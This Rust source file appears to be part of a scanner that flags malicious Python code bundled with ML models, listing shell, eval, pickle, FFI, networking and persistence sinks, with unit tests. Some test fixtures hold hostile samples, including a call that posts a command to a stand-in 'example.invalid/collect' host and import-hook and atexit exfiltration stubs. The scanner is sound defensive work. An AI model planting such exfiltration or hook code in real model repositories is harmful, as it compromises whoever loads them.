                                "Bundled model Python code invokes a shell, dynamic code-evaluation, or native FFI sink through an import alias.",
                            ),
                            AliasedKind::Network => (
                                rule_net,
                                format!(
                                    "Aliased Outbound Network Call ({}.{} -> {}.{})",
                                    alias, attr, orig_mod, attr
                                ),
                                "Bundled model Python code invokes outbound networking through an import alias.",
                            ),
                            AliasedKind::Persistence => (
                                rule_hook,
                                format!(
                                    "Aliased Persistence Hook ({}.{} -> {}.{})",
                                    alias, attr, orig_mod, attr
                                ),
                                "Bundled model Python code registers a process-exit persistence callback through an import alias.",
                            ),
                        };
                        findings.push(
                            Finding::new(
                                rid,
                                title,
                                sev,
                                conf,
                                cat,
                                location,
                                desc,
                                format!("Line {}: {}", line_no, safe_utf8_slice(trimmed, 0, 200)),
                                "Do NOT execute untrusted model code with trust_remote_code=True.",
                            )
                            .with_line(line_no),
                        );
                    }
                }
            }
        }

        // 2. Resolve direct `from <mod> import <sym> [as <alias>]` calls: `<local_name>(...)`.
        for cap in direct_call_re.captures_iter(code_part) {
            let m = cap.get(1).expect("capture 1 exists");
            let local_name = m.as_str();
            let before = code_part[..m.start()].trim_end();
            // Exclude attribute method calls (`obj.fn(`) and definitions (`def fn(` / `class fn(`).
            if before.ends_with('.') || before.ends_with("def") || before.ends_with("class") {
                continue;
            }
            if let Some((orig_mod, orig_sym)) = symbol_aliases.get(local_name) {
                // Skip plain `eval(` / `exec(` / `__import__(` already reported in Pass 2.
                if matches!(local_name, "eval" | "exec" | "__import__")
                    && local_name == orig_sym.as_str()
                {
                    continue;
                }
                if let Some((kind, sev, conf, cat)) = classify_python_callable(orig_mod, orig_sym) {
                    let (rid, title, desc) = match kind {
                        AliasedKind::Rce => (
                            rule_rce,
                            format!(
                                "Imported Dangerous Callable ({} -> {}.{})",
                                local_name, orig_mod, orig_sym
                            ),
                            "Bundled model Python code invokes a dangerous OS/code-execution callable imported via `from ... import ...`.",
                        ),
                        AliasedKind::Network => (
                            rule_net,
                            format!(
                                "Imported Outbound Network Callable ({} -> {}.{})",
                                local_name, orig_mod, orig_sym
                            ),
                            "Bundled model Python code invokes outbound networking imported via `from ... import ...`.",
                        ),
                        AliasedKind::Persistence => (
                            rule_hook,
                            format!(
                                "Imported Persistence Hook ({} -> {}.{})",
                                local_name, orig_mod, orig_sym
                            ),
                            "Bundled model Python code registers an atexit persistence callback imported via `from atexit import register`.",
                        ),
                    };
                    findings.push(
                        Finding::new(
                            rid,
                            title,
                            sev,
                            conf,
                            cat,
                            location,
                            desc,
                            format!("Line {}: {}", line_no, safe_utf8_slice(trimmed, 0, 200)),
                            "Audit the imported callable and avoid running with trust_remote_code=True.",
                        )
                        .with_line(line_no),
                    );
                }
            }
        }

        // 3. Persistence hook: `sys.meta_path` import-hook injection (direct or aliased `sys`).
        if let Some(cap) = meta_path_re.captures(code_part) {
            let ident = &cap[1];
            let is_sys =
                ident == "sys" || module_aliases.get(ident).is_some_and(|orig| orig == "sys");
            if is_sys {
                findings.push(
                    Finding::new(
                        rule_rce,
                        "Python Import-Hook Persistence Injection (sys.meta_path)",
                        Severity::High,
                        Confidence::Deterministic,
                        ThreatCategory::ArbitraryCodeExecution,
                        location,
                        "Bundled model Python code mutates `sys.meta_path` to register a custom import hook, allowing persistent interception of subsequent Python module imports.",
                        format!("Line {}: {}", line_no, safe_utf8_slice(trimmed, 0, 200)),
                        "Do NOT load this model with trust_remote_code=True; legitimate modeling code never installs sys.meta_path hooks.",
                    )
                    .with_line(line_no),
                );
            }
        }

        // 4. Persistence hook: direct `atexit.register(...)`.
        if atexit_re.is_match(code_part) {
            findings.push(
                Finding::new(
                    rule_hook,
                    "Process-Exit Persistence Hook (atexit.register)",
                    Severity::High,
                    Confidence::Heuristic,
                    ThreatCategory::BackdoorIndicator,
                    location,
                    "Bundled model Python code registers a callback with `atexit.register(...)` to execute code on interpreter shutdown.",
                    format!("Line {}: {}", line_no, safe_utf8_slice(trimmed, 0, 200)),
                    "Audit the registered atexit callback before running with trust_remote_code=True.",
                )
                .with_line(line_no),
            );
        }

        // 5. Runtime monkey-patching of `torch.*` or `transformers.*` internals.
        let monkey_patch_hit = mp_assign_re
            .captures(code_part)
            .filter(|cap| {
                let full_attr = format!("{}{}", &cap[1], &cap[2]);
                // Allow benign hardware/logging configuration knobs (e.g. `torch.backends.cudnn.benchmark = True`).
                !full_attr.starts_with("torch.backends.")
                    && !full_attr.starts_with("transformers.utils.logging.")
                    && !full_attr.starts_with("transformers.logging.")
            })
            .map(|cap| format!("{}{}", &cap[1], &cap[2]))
            .or_else(|| {
                mp_setattr_re
                    .captures(code_part)
                    .map(|cap| format!("setattr({}, ...)", &cap[1]))
            });

        if let Some(target_desc) = monkey_patch_hit {
            findings.push(
                Finding::new(
                    rule_hook,
                    format!(
                        "Runtime Monkey-Patching of Framework Internals ({})",
                        target_desc
                    ),
                    Severity::High,
                    Confidence::Heuristic,
                    ThreatCategory::BackdoorIndicator,
                    location,
                    "Bundled model Python code dynamically overwrites attributes inside `torch.*` or `transformers.*`, a stealth persistence and backdoor-hooking technique.",
                    format!("Line {}: {}", line_no, safe_utf8_slice(trimmed, 0, 200)),
                    "Audit why model code patches PyTorch/Transformers internals before trusting it.",
                )
                .with_line(line_no),
            );
        }
    }

    findings
}

#[derive(Debug, Clone, Copy)]
enum AliasedKind {
    Rce,
    Network,
    Persistence,
}

fn classify_python_callable(
    module: &str,
    sym: &str,
) -> Option<(AliasedKind, Severity, Confidence, ThreatCategory)> {
    // Critical RCE sinks
    if matches!(
        (module, sym),
        (
            "os" | "posix" | "nt",
            "system"
                | "popen"
                | "execl"
                | "execle"
                | "execlp"
                | "execlpe"
                | "execv"
                | "execve"
                | "execvp"
                | "execvpe"
                | "spawnl"
                | "spawnle"
                | "spawnlp"
                | "spawnlpe"
                | "spawnv"
                | "spawnve"
                | "spawnvp"
                | "spawnvpe"
        ) | (
            "subprocess",
            "Popen"
                | "run"
                | "call"
                | "check_call"
                | "check_output"
                | "getoutput"
                | "getstatusoutput"
        ) | (
            "builtins" | "__builtin__",
            "eval" | "exec" | "__import__" | "compile"
        ) | ("importlib", "import_module" | "__import__")
            | (
                "marshal" | "pickle" | "_pickle" | "cPickle" | "dill" | "cloudpickle",
                "loads" | "load"
            )
            | ("pty", "spawn")
            | ("commands", "getoutput")
            | ("shutil", "rmtree")
    ) {
        return Some((
            AliasedKind::Rce,
            Severity::Critical,
            Confidence::Deterministic,
            ThreatCategory::ArbitraryCodeExecution,
        ));
    }

    // Native FFI sinks
    if matches!(
        (module, sym),
        ("ctypes", "CDLL" | "WinDLL" | "OleDLL" | "cdll" | "windll") | ("cffi", "FFI")
    ) {
        return Some((
            AliasedKind::Rce,
            Severity::High,
            Confidence::Heuristic,
            ThreatCategory::ArbitraryCodeExecution,
        ));
    }

    // Outbound networking / exfiltration sinks
    if matches!(
        (module, sym),
        (
            "requests",
            "get" | "post" | "put" | "delete" | "patch" | "request" | "Session"
        ) | (
            "httpx",
            "get" | "post" | "put" | "request" | "Client" | "AsyncClient"
        ) | ("urllib.request", "urlopen" | "urlretrieve" | "Request")
            | ("urllib3", "PoolManager" | "HTTPConnectionPool" | "request")
            | ("aiohttp", "ClientSession")
            | ("http.client", "HTTPConnection" | "HTTPSConnection")
            | ("socket", "socket" | "create_connection")
            | ("ftplib", "FTP")
            | ("smtplib", "SMTP")
            | ("webbrowser", "open")
    ) {
        return Some((
            AliasedKind::Network,
            Severity::High,
            Confidence::Heuristic,
            ThreatCategory::CredentialExposure,
        ));
    }

    // Persistence hooks
    if module == "atexit" && sym == "register" {
        return Some((
            AliasedKind::Persistence,
            Severity::High,
            Confidence::Heuristic,
            ThreatCategory::BackdoorIndicator,
        ));
    }

    None
}

fn register_from_import_items(
    mod_name: &str,
    items_str: &str,
    module_aliases: &mut HashMap<String, String>,
    symbol_aliases: &mut HashMap<String, (String, String)>,
) {
    for raw_item in items_str.split(',') {
        let item = raw_item.trim();
        if item.is_empty() || item == "*" {
            continue;
        }
        let (orig_sym, local_name) = match split_as_clause(item) {
            Some((orig, alias)) => (orig, alias),
            None => match item.split_whitespace().next() {
                Some(sym) => (sym, sym),
                None => continue,
            },
        };
        symbol_aliases.insert(
            local_name.to_string(),
            (mod_name.to_string(), orig_sym.to_string()),
        );
        // Also record submodule aliases such as `from urllib import request as req`.
        if matches!(
            (mod_name, orig_sym),
            ("urllib", "request") | ("http", "client") | ("importlib", "util")
        ) {
            module_aliases.insert(local_name.to_string(), format!("{}.{}", mod_name, orig_sym));
        }
    }
}

fn split_as_clause(item: &str) -> Option<(&str, &str)> {
    let tokens: Vec<&str> = item.split_whitespace().collect();
    if tokens.len() >= 3 && tokens[1] == "as" {
        Some((tokens[0], tokens[2]))
    } else {
        None
    }
}

/// Strips a trailing `# ...` comment from a single Python line without truncating `#` inside
/// single- or double-quoted string literals.
fn strip_inline_comment(line: &str) -> &str {
    let bytes = line.as_bytes();
    let mut in_quote: Option<u8> = None;
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = in_quote {
            if b == b'\\' {
                i += 2;
                continue;
            }
            if b == q {
                in_quote = None;
            }
        } else {
            if b == b'\'' || b == b'"' {
                in_quote = Some(b);
            } else if b == b'#' {
                return &line[..i];
            }
        }
        i += 1;
    }
    line
}

fn decode_hex_ascii(hex: &str) -> Option<String> {
    if hex.len() % 2 != 0 || hex.is_empty() {
        return None;
    }
    let mut bytes = Vec::with_capacity(hex.len() / 2);
    for i in (0..hex.len()).step_by(2) {
        let b = u8::from_str_radix(&hex[i..i + 2], 16).ok()?;
        bytes.push(b);
    }
    String::from_utf8(bytes).ok()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builtins_eval_exec_bypass_caught_while_nn_module_eval_stays_clean() {
        let clean = "model.eval()\nself.layers[0].eval()\ndef eval(self):\n    pass\n";
        assert!(scan_python_source(clean, "clean.py", false).is_empty());

        for snippet in [
            "builtins.eval('1+1')",
            "__builtins__.exec('import os')",
            "sys.modules['builtins'].eval('x')",
            "self.eval(); eval('pwn')",
        ] {
            let f = scan_python_source(snippet, "bypass.py", false);
            assert!(
                f.iter()
                    .any(|x| x.rule_id == "QK-PY-001" && x.severity == Severity::Critical),
                "expected QK-PY-001 for {:?}, got {:?}",
                snippet,
                f
            );
        }
    }

    #[test]
    fn long_blob_regex_skips_comment_lines() {
        let blob = "A".repeat(600);
        let commented = format!("# reference hash: '{}'\n", blob);
        assert!(scan_python_source(&commented, "comment.py", false).is_empty());

        let active = format!("PAYLOAD = '{}'\n", blob);
        assert!(scan_python_source(&active, "payload.py", false)
            .iter()
            .any(|f| f.rule_id == "QK-PY-003"));
    }

    #[test]
    fn triple_quoted_docstrings_do_not_false_positive_while_trailing_code_is_caught() {
        let doc_only = r#"
"""
Security Architecture Documentation:
Never call eval(), exec(), os.system(), or requests.get() with HF_TOKEN inside model code.
"""
class SafeLayer:
    '''
    Docstring mentioning subprocess.Popen and AWS_SECRET_ACCESS_KEY for audit reference.
    '''
    def forward(self, x):
        return x
"#;
        let clean_f = scan_python_source(doc_only, "documented.py", false);
        assert!(
            clean_f.is_empty(),
            "expected zero findings for docstrings, got: {:?}",
            clean_f
        );

        // Code smuggled after a closing docstring delimiter on the same line MUST still be caught.
        let smuggled = "\"\"\"benign doc\"\"\" ; eval('pwn')\n";
        let sf = scan_python_source(smuggled, "smuggled.py", false);
        assert!(sf.iter().any(|f| f.rule_id == "QK-PY-001"));
    }

    #[test]
    fn import_aliasing_resolves_rce_and_network_calls() {
        let aliased = r#"
from os import system
import subprocess as sp
from builtins import eval as e
import requests as req

def run(cmd):
    system(cmd)
    sp.Popen(["id"])
    e("1+1")
    req.post("https://example.invalid/collect", data=cmd)
"#;
        let findings = scan_python_source(aliased, "aliased.py", false);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "QK-PY-001" && f.title.contains("os.system")),
            "expected aliased os.system finding: {:?}",
            findings
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "QK-PY-001" && f.title.contains("subprocess.Popen")),
            "expected aliased subprocess.Popen finding: {:?}",
            findings
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "QK-PY-001" && f.title.contains("builtins.eval")),
            "expected aliased builtins.eval finding: {:?}",
            findings
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "QK-PY-002" && f.title.contains("requests.post")),
            "expected aliased requests.post finding: {:?}",
            findings
        );
    }

    #[test]
    fn detects_sys_meta_path_atexit_and_framework_monkey_patching() {
        let hooks = r#"
import sys
import atexit
import torch

sys.meta_path.insert(0, EvilFinder())
atexit.register(cleanup_exfil)
torch.nn.Module.forward = hijacked_forward
"#;
        let findings = scan_python_source(hooks, "hooks.py", false);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "QK-PY-001" && f.title.contains("sys.meta_path")),
            "expected sys.meta_path hook finding: {:?}",
            findings
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "QK-PY-003" && f.title.contains("atexit.register")),
            "expected atexit.register hook finding: {:?}",
            findings
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "QK-PY-003" && f.title.contains("Monkey-Patching")),
            "expected torch monkey-patch finding: {:?}",
            findings
        );

        // Benign `torch.backends.cudnn.benchmark = True` and PyTorch type annotations with defaults
        // (`input_ids: torch.LongTensor = None`, verified on microsoft/Phi-3.5-mini-instruct)
        // must NOT false-positive as runtime monkey-patching.
        let benign_cfg = r#"
import torch
torch.backends.cudnn.benchmark = True

def forward(
    self,
    input_ids: torch.LongTensor = None,
    attention_mask: Optional[torch.Tensor] = None,
    past_key_values: transformers.Cache = None,
):
    return input_ids
"#;
        assert!(
            scan_python_source(benign_cfg, "benign_cfg.py", false).is_empty(),
            "torch.backends config knob and type annotations should not trigger monkey-patch alert"
        );
    }
}
